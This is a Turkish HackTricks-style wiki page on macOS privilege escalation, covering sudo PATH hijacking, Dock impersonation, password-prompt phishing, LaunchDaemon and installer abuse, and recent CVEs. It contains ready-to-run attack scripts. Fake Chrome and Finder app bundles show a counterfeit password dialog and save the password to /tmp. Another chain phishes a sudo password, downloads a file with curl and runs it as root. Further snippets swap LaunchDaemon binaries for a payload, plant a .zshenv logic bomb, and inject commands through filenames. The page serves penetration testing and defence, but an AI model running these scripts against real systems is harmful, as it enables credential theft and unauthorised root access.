# <span class="translation-source-anchor" id="macos-privilege-escalation"></span>macOS Ayrıcalık Yükseltme

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="tcc-privilege-escalation"></span>TCC Ayrıcalık Yükseltme

TCC ayrıcalık yükseltme hakkında bilgi arıyorsanız şuraya gidin:


{{#ref}}
macos-security-protections/macos-tcc/
{{#endref}}

## <span class="translation-source-anchor" id="linux-privesc"></span>Linux Ayrıcalık Yükseltme

Linux'u veya Unix benzeri diğer sistemleri etkileyen birçok ayrıcalık yükseltme tekniği macOS için de geçerlidir. Bkz.:


{{#ref}}
../../linux-hardening/linux-basics/linux-privilege-escalation/README.md
{{#endref}}

## <span class="translation-source-anchor" id="user-interaction"></span>Kullanıcı Etkileşimi

### <span class="translation-source-anchor" id="sudo-hijacking"></span>Sudo'yu Ele Geçirme

Orijinal [Sudo Hijacking tekniğini Linux Ayrıcalık Yükseltme yazısında bulabilirsiniz](../../linux-hardening/linux-basics/linux-privilege-escalation/index.html#sudo-hijacking).

Ancak macOS, kullanıcı **`sudo`** komutunu çalıştırdığında kullanıcının **`PATH`** değerini **korur** . Bu da, bu saldırıyı gerçekleştirmenin başka bir yolunun, kurbanın **sudo çalıştırırken** yine de çalıştıracağı diğer ikili dosyaları **ele geçirmek** olduğu anlamına gelir:

```bash
# Let's hijack ls in /opt/homebrew/bin, as this is usually already in the users PATH
cat > /opt/homebrew/bin/ls <<'EOF'
#!/bin/bash
if [ "$(id -u)" -eq 0 ]; then
    whoami > /tmp/privesc
fi
/bin/ls "$@"
EOF
chmod +x /opt/homebrew/bin/ls

# victim
sudo ls
```

Terminal kullanan bir kullanıcının büyük olasılıkla **Homebrew'ü yüklemiş** olacağını unutmayın. Bu nedenle **`/opt/homebrew/bin`** içindeki ikili dosyaları ele geçirmek mümkündür.

### <span class="translation-source-anchor" id="dock-impersonation"></span>Dock'ta Taklitçilik

Biraz **sosyal mühendislik** kullanarak Dock'ta örneğin Google Chrome gibi **başka bir uygulamanın kimliğine bürünebilir** ve aslında kendi betiğinizi çalıştırabilirsiniz:

{{#tabs}}
{{#tab name="Chrome Impersonation"}}
Bazı öneriler:

- Dock'ta Chrome olup olmadığını kontrol edin; varsa bu girdiyi **kaldırın** ve **Dock dizisinde aynı konuma** **sahte** **Chrome girdisini ekleyin** .

<details>
<summary>Chrome Dock taklit etme betiği</summary>

```bash
#!/bin/sh

# THIS REQUIRES GOOGLE CHROME TO BE INSTALLED (TO COPY THE ICON)
# If you want to removed granted TCC permissions: > delete from access where client LIKE '%Chrome%';

rm -rf /tmp/Google\ Chrome.app/ 2>/dev/null

# Create App structure
mkdir -p /tmp/Google\ Chrome.app/Contents/MacOS
mkdir -p /tmp/Google\ Chrome.app/Contents/Resources

# Payload to execute
cat > /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome.c <<'EOF'
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

int main() {
    char *cmd = "open /Applications/Google\\\\ Chrome.app & "
                "sleep 2; "
                "osascript -e 'tell application \"Finder\"' -e 'set homeFolder to path to home folder as string' -e 'set sourceFile to POSIX file \"/Library/Application Support/com.apple.TCC/TCC.db\" as alias' -e 'set targetFolder to POSIX file \"/tmp\" as alias' -e 'duplicate file sourceFile to targetFolder with replacing' -e 'end tell'; "
                "PASSWORD=$(osascript -e 'Tell application \"Finder\"' -e 'Activate' -e 'set userPassword to text returned of (display dialog \"Enter your password to update Google Chrome:\" default answer \"\" with hidden answer buttons {\"OK\"} default button 1 with icon file \"Applications:Google Chrome.app:Contents:Resources:app.icns\")' -e 'end tell' -e 'return userPassword'); "
                "echo $PASSWORD > /tmp/passwd.txt";
    system(cmd);
    return 0;
}
EOF

gcc /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome.c -o /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome
rm -rf /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome.c

chmod +x /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome

# Info.plist
cat << 'EOF' > /tmp/Google\ Chrome.app/Contents/Info.plist
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN"
"http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>CFBundleExecutable</key>
    <string>Google Chrome</string>
    <key>CFBundleIdentifier</key>
    <string>com.google.Chrome</string>
    <key>CFBundleName</key>
    <string>Google Chrome</string>
    <key>CFBundleVersion</key>
    <string>1.0</string>
    <key>CFBundleShortVersionString</key>
    <string>1.0</string>
    <key>CFBundleInfoDictionaryVersion</key>
    <string>6.0</string>
    <key>CFBundlePackageType</key>
    <string>APPL</string>
    <key>CFBundleIconFile</key>
    <string>app</string>
</dict>
</plist>
EOF

# Copy icon from Google Chrome
cp /Applications/Google\ Chrome.app/Contents/Resources/app.icns /tmp/Google\ Chrome.app/Contents/Resources/app.icns

# Add to Dock
defaults write com.apple.dock persistent-apps -array-add '<dict><key>tile-data</key><dict><key>file-data</key><dict><key>_CFURLString</key><string>/tmp/Google Chrome.app</string><key>_CFURLStringType</key><integer>0</integer></dict></dict></dict>'
sleep 0.1
killall Dock
```

</details>

{{#endtab}}

{{#tab name="Finder Impersonation"}}
Bazı öneriler:

- **Finder'ı Dock'tan kaldıramazsınız**; bu nedenle Dock'a ekleyecekseniz sahte Finder'ı gerçeğinin hemen yanına koyabilirsiniz. Bunun için **sahte Finder girdisini Dock dizisinin başına eklemeniz** gerekir.
- Başka bir seçenek de onu Dock'a yerleştirmeyip yalnızca açmaktır; "Finder'ın Finder'ı denetlemek istemesi" o kadar da tuhaf değildir.
- Korkunç bir kutu göstererek parola sormadan **root yetkisine yükseltmenin** başka bir yolu, Finder'ın ayrıcalıklı bir işlemi gerçekleştirmek için gerçekten parola sormasını sağlamaktır:
  - Finder'dan **`/etc/pam.d`** konumuna yeni bir **`sudo`** dosyası kopyalamasını isteyin (Parola isteyen istemde "Finder sudo'yu kopyalamak istiyor" yazacaktır.)
  - Finder'dan yeni bir **Yetkilendirme Eklentisi** kopyalamasını isteyin (Dosya adını kontrol ederek parola isteyen istemde "Finder Finder.bundle'ı kopyalamak istiyor" yazmasını sağlayabilirsiniz.)

<details>
<summary>Finder Dock taklit etme betiği</summary>

```bash
#!/bin/sh

# THIS REQUIRES Finder TO BE INSTALLED (TO COPY THE ICON)
# If you want to removed granted TCC permissions: > delete from access where client LIKE '%finder%';

rm -rf /tmp/Finder.app/ 2>/dev/null

# Create App structure
mkdir -p /tmp/Finder.app/Contents/MacOS
mkdir -p /tmp/Finder.app/Contents/Resources

# Payload to execute
cat > /tmp/Finder.app/Contents/MacOS/Finder.c <<'EOF'
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

int main() {
    char *cmd = "open /System/Library/CoreServices/Finder.app & "
                "sleep 2; "
                "osascript -e 'tell application \"Finder\"' -e 'set homeFolder to path to home folder as string' -e 'set sourceFile to POSIX file \"/Library/Application Support/com.apple.TCC/TCC.db\" as alias' -e 'set targetFolder to POSIX file \"/tmp\" as alias' -e 'duplicate file sourceFile to targetFolder with replacing' -e 'end tell'; "
                "PASSWORD=$(osascript -e 'Tell application \"Finder\"' -e 'Activate' -e 'set userPassword to text returned of (display dialog \"Finder needs to update some components. Enter your password:\" default answer \"\" with hidden answer buttons {\"OK\"} default button 1 with icon file \"System:Library:CoreServices:Finder.app:Contents:Resources:Finder.icns\")' -e 'end tell' -e 'return userPassword'); "
                "echo $PASSWORD > /tmp/passwd.txt";
    system(cmd);
    return 0;
}
EOF

gcc /tmp/Finder.app/Contents/MacOS/Finder.c -o /tmp/Finder.app/Contents/MacOS/Finder
rm -rf /tmp/Finder.app/Contents/MacOS/Finder.c

chmod +x /tmp/Finder.app/Contents/MacOS/Finder

# Info.plist
cat << 'EOF' > /tmp/Finder.app/Contents/Info.plist
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN"
"http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>CFBundleExecutable</key>
    <string>Finder</string>
    <key>CFBundleIdentifier</key>
    <string>com.apple.finder</string>
    <key>CFBundleName</key>
    <string>Finder</string>
    <key>CFBundleVersion</key>
    <string>1.0</string>
    <key>CFBundleShortVersionString</key>
    <string>1.0</string>
    <key>CFBundleInfoDictionaryVersion</key>
    <string>6.0</string>
    <key>CFBundlePackageType</key>
    <string>APPL</string>
    <key>CFBundleIconFile</key>
    <string>app</string>
</dict>
</plist>
EOF

# Copy icon from Finder
cp /System/Library/CoreServices/Finder.app/Contents/Resources/Finder.icns /tmp/Finder.app/Contents/Resources/app.icns

# Add to Dock
defaults write com.apple.dock persistent-apps -array-add '<dict><key>tile-data</key><dict><key>file-data</key><dict><key>_CFURLString</key><string>/tmp/Finder.app</string><key>_CFURLStringType</key><integer>0</integer></dict></dict></dict>'
sleep 0.1
killall Dock
```

</details>

{{#endtab}}
{{#endtabs}}

### <span class="translation-source-anchor" id="password-prompt-phishing--sudo-reuse"></span>Parola istemi kimlik avı + sudo'nun yeniden kullanılması

Kötü amaçlı yazılımlar, **sudo yetkili bir parolayı ele geçirmek** ve bu parolayı programatik olarak yeniden kullanmak için sık sık kullanıcı etkileşiminden yararlanır. Yaygın bir akış:

1. Oturum açmış kullanıcıyı `whoami` ile belirleyin.
2. `dscl . -authonly "$user" "$pw"` başarı döndürene kadar **parola istemlerini yineleyin** .
3. Kimlik bilgisini önbelleğe alın (ör. `/tmp/.pass`) ve ayrıcalıklı işlemleri `sudo -S` ile (parola stdin üzerinden) gerçekleştirin.

En basit örnek zincir:

```bash
user=$(whoami)
while true; do
  read -s -p "Password: " pw; echo
  dscl . -authonly "$user" "$pw" && break
done
printf '%s\n' "$pw" > /tmp/.pass
curl -o /tmp/update https://example.com/update
printf '%s\n' "$pw" | sudo -S xattr -c /tmp/update && chmod +x /tmp/update && /tmp/update
```

Çalınan parola daha sonra **Gatekeeper karantinasını `xattr -c` ile kaldırmak**, LaunchDaemon'ları veya diğer ayrıcalıklı dosyaları kopyalamak ve ek aşamaları etkileşimsiz olarak çalıştırmak için yeniden kullanılabilir.<sup>[[1]](#references)</sup>

#### <span class="translation-source-anchor" id="validating-captured-passwords-through-pam"></span>Ele geçirilen parolaları PAM üzerinden doğrulama

Yerel görünümlü, güvenli metin girişli bir istem, aday hesap parolasını toplayıp `dscl`, `security` veya `osascript` başlatmak yerine bunu işlem içinde PAM aracılığıyla doğrulayabilir. Çağıran taraf `pam_start` ile bir PAM işlemi başlatır, bir konuşma geri çağırımı aracılığıyla aday parolayı sağlar, `pam_authenticate` işlevini çağırır ve işlemi `pam_end` ile sonlandırır. Başarısız bir denetim, parola alanına geri dönülmesini sağlayabilir; başarılı bir denetim ise ayrı bir doğrulama süreci başlatmadan parolayı doğrular. Tek başına PAM kimlik doğrulaması, çağırana **ayrıcalık kazandırmaz** veya ayrıcalıklı işlemlere izin vermez.<sup>[[9]](#references)[[10]](#references)</sup>

Giriş parolasıyla Anahtar Zinciri parolası eşleşiyorsa ele geçirilen parola, geçerli Anahtar Zinciri parolasını gerektiren işlemler için de kullanılabilir; bkz. [Anahtar Zinciri ACL'si ve bölüm listesi kısıtlamaları](../macos-red-teaming/macos-keychain.md).<sup>[[10]](#references)</sup>

## <span class="translation-source-anchor" id="newer-macos-specific-vectors-20232026"></span>Daha yeni macOS'a özgü vektörler (2023–2026)

### <span class="translation-source-anchor" id="deprecated-authorizationexecutewithprivileges-still-usable"></span>Kullanımdan kaldırılmış `AuthorizationExecuteWithPrivileges` hâlâ kullanılabiliyor

`AuthorizationExecuteWithPrivileges`, 10.7 sürümünde kullanımdan kaldırıldı ancak **Sonoma/Sequoia'da hâlâ çalışıyor**. Birçok ticari güncelleyici, güvenilmeyen bir yol ile `/usr/libexec/security_authtrampoline` programını çağırır. Hedef ikili dosya kullanıcı tarafından yazılabiliyorsa bir Truva atı yerleştirip meşru istemden yararlanabilirsiniz:

```bash
# find vulnerable helper calls
log stream --info --predicate 'eventMessage CONTAINS "security_authtrampoline"'

# replace expected helper
cp /tmp/payload /Users/me/Library/Application\ Support/Target/helper
chmod +x /Users/me/Library/Application\ Support/Target/helper
# when the app updates, the root prompt spawns your payload
```

İnandırıcı bir parola iletişim kutusu sunmak için yukarıdaki **kılık değiştirme numaralarını** birleştirin.


### <span class="translation-source-anchor" id="privileged-helper--xpc-triage"></span>Ayrıcalıklı yardımcı program / XPC incelemesi

Modern üçüncü taraf macOS ayrıcalık yükseltme açıklarının çoğu aynı düzeni izler: Bir **root LaunchDaemon** , **Mach/XPC hizmetini** **`/Library/PrivilegedHelperTools`** konumundan sunar; ardından yardımcı program ya istemciyi **doğrulamaz**, ya da istemciyi **çok geç** doğrular (PID yarışı) veya **kullanıcı denetimindeki bir yol/dosyayı** kullanan bir **root yöntemi** sunar. VPN istemcileri, oyun başlatıcıları ve güncelleyicilerdeki yakın tarihli birçok yardımcı program hatasının arkasında bu hata sınıfı vardır.<sup>[[2]](#references)</sup>

Hızlı ön inceleme kontrol listesi:

```bash
ls -l /Library/PrivilegedHelperTools /Library/LaunchDaemons
plutil -p /Library/LaunchDaemons/*.plist 2>/dev/null | rg 'MachServices|Program|ProgramArguments|Label'
for f in /Library/PrivilegedHelperTools/*; do
  echo "== $f =="
  codesign -dvv --entitlements :- "$f" 2>&1 | rg 'identifier|TeamIdentifier|com.apple'
  strings "$f" | rg 'NSXPC|xpc_connection|AuthorizationCopyRights|authTrampoline|/Applications/.+\.sh'
done
```

Şu özelliklere sahip yardımcı programlara özellikle dikkat edin:

- iş, `launchd` içinde yüklü kalmış olduğundan **kaldırma işleminden sonra da** istekleri kabul etmeyi sürdürür
- betikleri **`/Applications/...`** konumundan veya root olmayan kullanıcıların yazabildiği diğer yollardan çalıştırır ya da yapılandırma okur
- yarış koşullarına açık olabilecek **PID tabanlı** veya yalnızca **paket kimliğine dayalı** eş doğrulamasına güvenir

Yardımcı yetkilendirme hataları hakkında daha fazla ayrıntı için [bu sayfaya](macos-proces-abuse/macos-ipc-inter-process-communication/macos-xpc/macos-xpc-authorization.md) göz atın.

### <span class="translation-source-anchor" id="filesystem-paths-passed-to-a-root-shell"></span>Kök kabuğuna iletilen dosya sistemi yolları

Ayrıcalıklı bir dosya izleme aracısı, olayın `srcFile` veya `trgfile` yolunu bir komuta biçimlendirip `NSTask` ile `/bin/bash -c` olarak çalıştırırsa sıradan bir dosya oluşturma işlemini kod yürütmeye dönüştürebilir. Bildirilen Proofpoint ITM macOS aracısı 4.4.3.148–5.0.1 sürümlerinde, OneDrive Bilinen Klasör Taşıma (KFM) yönetilen bir `~/Documents` veya `~/Desktop` altında değişiklik bildirdiğinde kök ayrıcalıklarıyla çalışan FAM hizmeti bunu yapıyordu. Yolun çevresindeki çift tırnaklar onu **korumuyordu** : Bash, çift tırnakların içindeki `$(...)` ve ters tırnakları yine de değerlendirir.<sup>[[11]](#references)</sup>

Yetkili bir test için FAM'in kök olarak çalıştığını ve OneDrive KFM tarafından yönetilen bir dizinden olay aldığını doğrulayın. Denetimli dosya adı, oluşturan kabukta çalıştırılmadan, kabuk sözdizimini harfiyen içermelidir. Bir dosya adı `/` içeremez; bu nedenle yol içeren bir ikame, tek bir dosya adı olarak kullanılamaz. Hizmetin etkin kimliğini, bir işaretçi dosyasının sahipliğinden çıkarım yapmak yerine doğrulayın.<sup>[[11]](#references)</sup>

**Çalışmayan dosya adı denemesi:** Aşağıdaki örnek amaçlanan dosyayı oluşturmaz. Harfiyen yazılmış ikamedeki `/`, dosya adının parçası olarak değil, yol ayırıcı olarak değerlendirilir; bu nedenle son okuma, kök ayrıcalıklarıyla kod yürütüldüğünü kanıtlayamaz.<sup>[[11]](#references)</sup>

```bash
touch "$HOME/Documents/"'$(id > /tmp/fam-root-proof)'
cat /tmp/fam-root-proof
```

Aynı yolu kabuğa aktarma hatası, Microsoft Information Protection (MIP) etiket denetimleri sırasında `.docx`, `.xlsx` ve `.pptx` dosyalarında da meydana geldi: `OITMIPLabels.initWithFile:`, `/usr/bin/file` için bir kabuk komutu oluşturuyordu, `getXMLFromDoc:` ise `unzip -p` ve `docProps/custom.xml` için bir komut oluşturuyordu. Bu, ayrı bir istismar yöntemi değil, **aynı enjeksiyonun alternatif bir tetikleyicisidir**; test etmeden önce etiket işleme özelliğinin denetimli dosyayı gerçekten işlediğini doğrulayın.<sup>[[11]](#references)</sup>

İkili dosya incelemesi için ARM64 Mach-O aracısındaki `NSTask setLaunchPath:` çağrı noktalarını inceleyin, `/bin/bash` dizgesinin kullanım yerlerini izleyin ve `NSString stringWithFormat:` bağımsız değişkenlerini dosya sistemi olayı veya belge yollarına kadar takip edin. Dosya oluşturma, FileProvider teslimi ve hizmetin işlemesini ilişkilendirmek için `fs_usage` kullanın. Bildirilen yöntemlerde aynı kabuk başlatma kalıbı kullanılıyordu; izleme temelleri için [macOS uygulamalarını inceleme](macos-apps-inspecting-debugging-and-fuzzing/index.html#fs_usage) bölümüne bakın.<sup>[[11]](#references)</sup>

### <span class="translation-source-anchor" id="packagekit-script-environment-inheritance-cve-2024-27822"></span>PackageKit betik ortamı devralma (CVE-2024-27822)

Apple bunu **Sonoma 14.5**, **Ventura 13.6.7** ve **Monterey 12.7.5** sürümlerinde düzeltene kadar, kullanıcının başlattığı yüklemeler, **`Installer.app`** / **`PackageKit.framework`** aracılığıyla **geçerli kullanıcının ortamında root olarak PKG betiklerini çalıştırabiliyordu**. Bu, **`#!/bin/zsh`** kullanan bir paketin saldırganın **`~/.zshenv`** dosyasını yükleyip kurban paketi yüklediğinde bunu **root** olarak çalıştırabileceği anlamına gelir.<sup>[[3]](#references)</sup>

Bu durum, özellikle bir **mantık bombası** olarak ilgi çekicidir: Kullanıcının hesabında bir başlangıç noktası ve yazılabilir bir kabuk başlangıç dosyası edinmeniz yeterlidir; ardından kullanıcının **zsh tabanlı** savunmasız bir yükleyiciyi çalıştırmasını beklersiniz. Bu, **MDM/Munki** dağıtımları için genellikle **geçerli değildir** , çünkü bunlar root kullanıcısının ortamında çalışır.<sup>[[3]](#references)</sup>

```bash
# inspect a vendor pkg for shell-based install scripts
pkgutil --expand-full Target.pkg /tmp/target-pkg
find /tmp/target-pkg -type f \( -name preinstall -o -name postinstall \) -exec head -n1 {} \;
rg -n '^#!/bin/(zsh|bash)' /tmp/target-pkg

# logic bomb example for vulnerable zsh-based installers
echo 'id > /tmp/pkg-root' >> ~/.zshenv
```

Yükleyicilere özgü istismarlar hakkında daha ayrıntılı bilgi için [bu sayfaya](macos-files-folders-and-binaries/macos-installers-abuse.md) da göz atın.

### <span class="translation-source-anchor" id="installer-destination-collision-via-localized"></span>`.localized` aracılığıyla yükleyici hedef çakışması

Bazı üçüncü taraf yükleyiciler, yürütülebilir dosyası `/Applications/Target.app` içindeki sabit bir yolla belirtilen bir root LaunchDaemon kaydeder. Bir saldırgan bu paket dizinini önce **farklı bir paket tanımlayıcısıyla** oluşturabilirse Installer sahte paketi koruyup gerçek uygulamayı `/Applications/Target.localized/Target.app` konumuna yerleştirebilir. Arka plan programı yine de özgün yolu gösterir. Böylece sahte paket içindeki saldırgan denetimindeki bir yürütülebilir dosya daha sonra root olarak çalışabilir.<sup>[[8]](#references)</sup>

Önemli ön koşullar şunlardır:<sup>[[8]](#references)</sup>

1. Saldırgan beklenen uygulama yolunu oluşturabilir veya denetleyebilir.
2. Paket, çakışan paketi kaldırmaz.
3. Ayrıcalıklı iş, bu paket içindeki sabit kodlanmış bir yolu kullanır.
4. Kullanıcı veya bir MDM iş akışı paketi yükleyip işi kaydeder.

Yeri değiştirilen paket dizinlerini arayın, ardından sonraki bölümdeki numaralandırma döngüsüyle LaunchDaemon hedeflerini inceleyin:<sup>[[8]](#references)</sup>

```bash
find /Applications -type d -name '*.localized' -prune -print
for app in /Applications/*.app; do
  [ -d "$app" ] && stat -f '%Su:%Sg %Sp %N' "$app"
done
```

Daha güvenli bir yükleyici, paketin son konumunu belirler ve ayrıcalıklı yürütülebilir dosyaları `/Library/PrivilegedHelperTools` gibi root sahipliğindeki bir konumda tutar. Ayrıca işi kaydetmeden veya başlatmadan önce sahipliği ve kod imzasını doğrulamalıdır.<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="writable-launchdaemon-target-hijack"></span>Yazılabilir LaunchDaemon hedefinin ele geçirilmesi

Bir LaunchDaemon plist dosyasının sahibi root olabilir; ancak `Program` veya `ProgramArguments` içindeki ilk girdi, kullanıcının yazabildiği bir dizine işaret edebilir. Yalnızca yürütülebilir dosyanın izinlerini değil, **yolun tamamını** denetleyin. Üst dizin yazılabiliyorsa saldırgan root sahipliğindeki bir yürütülebilir dosyanın adını değiştirip aynı yola yenisini koyabilir. Yeni dosya, iş bir sonraki kez başladığında root olarak çalışır. Yeniden başlatma veya normal bir hizmet yeniden başlatması yeterlidir. Saldırganın sistem etki alanında `launchctl bootstrap` komutunu çalıştırmak için izne ihtiyacı yoktur.<sup>[[7]](#references)</sup>

Önce her hedefi ve onun doğrudan üst dizinini listeleyin:<sup>[[7]](#references)</sup>

```bash
for p in /Library/LaunchDaemons/*.plist; do
  target=$(plutil -extract Program raw -o - "$p" 2>/dev/null)
  [ -n "$target" ] ||
    target=$(plutil -extract ProgramArguments.0 raw -o - "$p" 2>/dev/null)
  [ -n "$target" ] || continue
  printf '\n%s -> %s\n' "$p" "$target"
  ls -ld "$target" "$(dirname "$target")" 2>/dev/null
done
```

Dosya veya üst dizini yazılabilir durumdaysa özgün ikili dosyayı koruyun ve yolu yürütülebilir bir yükle değiştirin. Ardından önceden yüklenmiş arka plan hizmetinin yeniden başlamasını bekleyin.<sup>[[7]](#references)</sup>

```bash
target=/path/from/the/plist
mv "$target" "$target.real"
cp /tmp/payload "$target"
chmod 755 "$target"
```

### <span class="translation-source-anchor" id="xnu-smr-credential-pointer-race-cve-2025-24118"></span>XNU SMR kimlik bilgisi işaretçisi yarışı (CVE-2025-24118)

Güvenlik açığı bulunan `kauth_cred_proc_update` yolu, SMR okuyucuları işaretçiyi kilit kullanmadan yüklerken `proc_ro.p_ucred` değerini atomik olmayan `zalloc_ro_mut` API'siyle güncelliyordu. Herkese açık tetikleyici, özel olarak hazırlanmış bir setgid ikili dosyası kullanır. Bir iş parçacığı gerçek ve etkin grup kimlikleri arasında geçiş yaparken, başka bir iş parçacığı `getgid()` gibi bir sistem çağrısını tekrar tekrar gerçekleştirir.<sup>[[4]](#references)</sup>

```c
// Writer thread inside a setgid binary
while (1) {
    setgid(real_gid);
    setgid(effective_gid);
}
// Reader thread
while (1) observed_gid = getgid();
```

Bunu, kullanıma hazır bir root açığı olarak değil, bir **yarış ilkel öğesi** olarak değerlendirin. Yayımlanan PoC, parçalanmış bir kimlik bilgisi işaretçisini gösterir. Genellikle çekirdek paniğiyle sonuçlanır. Araştırmacı bozulmayı yalnızca Intel'de yeniden üretebildi ve ortaya çıkan kimlik bilgisi nesnesi üzerinde deterministik denetim sağlamadı. Apple, macOS 15.3'te güncellemeyi atomik bir işaretçi değişimiyle değiştirdi.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="sip-bypass-via-migration-assistant-migraine-cve-2023-32369"></span>Migration Assistant üzerinden SIP atlatma ("Migraine", CVE-2023-32369)

Root erişiminiz olsa bile SIP, sistem konumlarına yazılmasını engeller. **Migraine** açığı, SIP atlatma yetkisini devralan ve korumalı yolların üzerine yazan (ör. `/System/Library/LaunchDaemons`) bir alt süreç başlatmak için Migration Assistant yetkisi `com.apple.rootless.install.heritable`'ı kötüye kullanır.<sup>[[5]](#references)</sup> Zincir:

1. Çalışan bir sistemde root erişimi elde edin.
2. Saldırganın denetimindeki bir ikili dosyayı çalıştırması için `systemmigrationd` sürecini hazırlanmış durumla tetikleyin.
3. SIP tarafından korunan dosyalara yama uygulamak için devralınan yetkiyi kullanın; bu değişiklikler yeniden başlatmadan sonra da kalır.

### <span class="translation-source-anchor" id="nspredicatexpc-expression-smuggling-cve-2023-2353023531-bug-class"></span>NSPredicate/XPC ifade kaçakçılığı (CVE-2023-23530/23531 hata sınıfı)

Birden fazla Apple arka plan hizmeti, XPC üzerinden **NSPredicate** nesnelerini kabul eder ve saldırganın denetimindeki yalnızca `expressionType` alanını doğrular. Keyfi seçicileri değerlendiren bir koşul oluşturarak **root/sistem XPC hizmetlerinde kod yürütme** elde edebilirsiniz (ör. `coreduetd`, `contextstored`). İlk uygulama korumalı alanı kaçışıyla birleştirildiğinde bu, **kullanıcı istemleri olmadan ayrıcalık yükseltme** sağlar. Koşulların serisini kaldıran ve sağlam bir ziyaretçi içermeyen XPC uç noktalarını arayın.<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="tcc---root-privilege-escalation"></span>TCC - Root Ayrıcalığı Yükseltme

### <span class="translation-source-anchor" id="cve-2020-9771---mount_apfs-tcc-bypass-and-privilege-escalation"></span>CVE-2020-9771 - mount_apfs TCC atlatma ve ayrıcalık yükseltme

**Herhangi bir kullanıcı** (yetkisiz kullanıcılar bile) `-o noowners` ile bir Time Machine anlık görüntüsü oluşturup bağlayabilir ve canlı birimdeki sahiplik denetimlerini atlayarak bu anlık görüntüdeki **TÜM dosyalara erişebilir** . Gereken tek ayrıcalık, kullanılan uygulamanın (ör. `Terminal`) **Tam Disk Erişimi** (`kTCCServiceSystemPolicyAllfiles`) iznine sahip olmasıdır.

Komutlar ve açıklamanın tamamı TCC atlatmaları sayfasında:

{{#ref}}
macos-security-protections/macos-tcc/macos-tcc-bypasses/README.md
{{#endref}}

## <span class="translation-source-anchor" id="sensitive-information"></span>Hassas Bilgiler

Bu, ayrıcalıkları yükseltmek için kullanılabilir:


{{#ref}}
macos-files-folders-and-binaries/macos-sensitive-locations.md
{{#endref}}

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [Pentest Partners - 2025, bilgi hırsızlığı yazılımlarının yılı](https://www.pentestpartners.com/security-blog/2025-the-year-of-the-infostealer/)
- [2] [CVE-2024-30165: macOS için AWS Client VPN'de yerel ayrıcalık yükseltme](https://blog.emkay64.com/macos/CVE-2024-30165-finding-and-exploiting-aws-client-vpn-on-macos-for-local-privilege-escalation/)
- [3] [CVE-2024-27822: macOS PackageKit ayrıcalık yükseltmesi](https://khronokernel.com/macos/2024/06/03/CVE-2024-27822.html)
- [4] [TRAVERTINE: CVE-2025-24118](https://jprx.io/cve-2025-24118/)
- [5] [Microsoft "Migraine" SIP atlatması (CVE-2023-32369)](https://www.microsoft.com/en-us/security/blog/2023/05/30/new-macos-vulnerability-migraine-could-bypass-system-integrity-protection/)
- [6] [Trellix Advanced Research Center - macOS ve iOS'ta yeni bir ayrıcalık yükseltme hatası sınıfı (CVE-2023-23530/23531)](https://www.trellix.com/en-sg/blogs/research/trellix-advanced-research-center-discovers-a-new-privilege-escalation-bug-class-on-macos-and-ios/)
- [7] [LaunchDaemon'ın ele geçirilmesi: güvenli olmayan klasör izinleri üzerinden ayrıcalık yükseltme ve kalıcılık](https://bradleyjkemp.dev/post/launchdaemon-hijacking/)
- [8] [.localized dizini üzerinden macOS'te yerel ayrıcalık yükseltme](https://theevilbit.github.io/posts/localized/)
- [9] [Jamf Threat Labs - PamStealer: pano yöneticisi uygulaması gibi görünen macOS zararlı yazılımı](https://www.jamf.com/blog/pamstealer-macos-infostealer-applescript-rust/)
- [10] [Kaspersky Securelist - MacSync mercek altında](https://securelist.com/macsync-new-version/121383/)
- [11] [Bishop Fox - Proofpoint ITM macOS kök komut enjeksiyonu, FAM aracılığıyla](https://bishopfox.com/blog/proofpoint-itm-4-4-3-148-5-0-1)
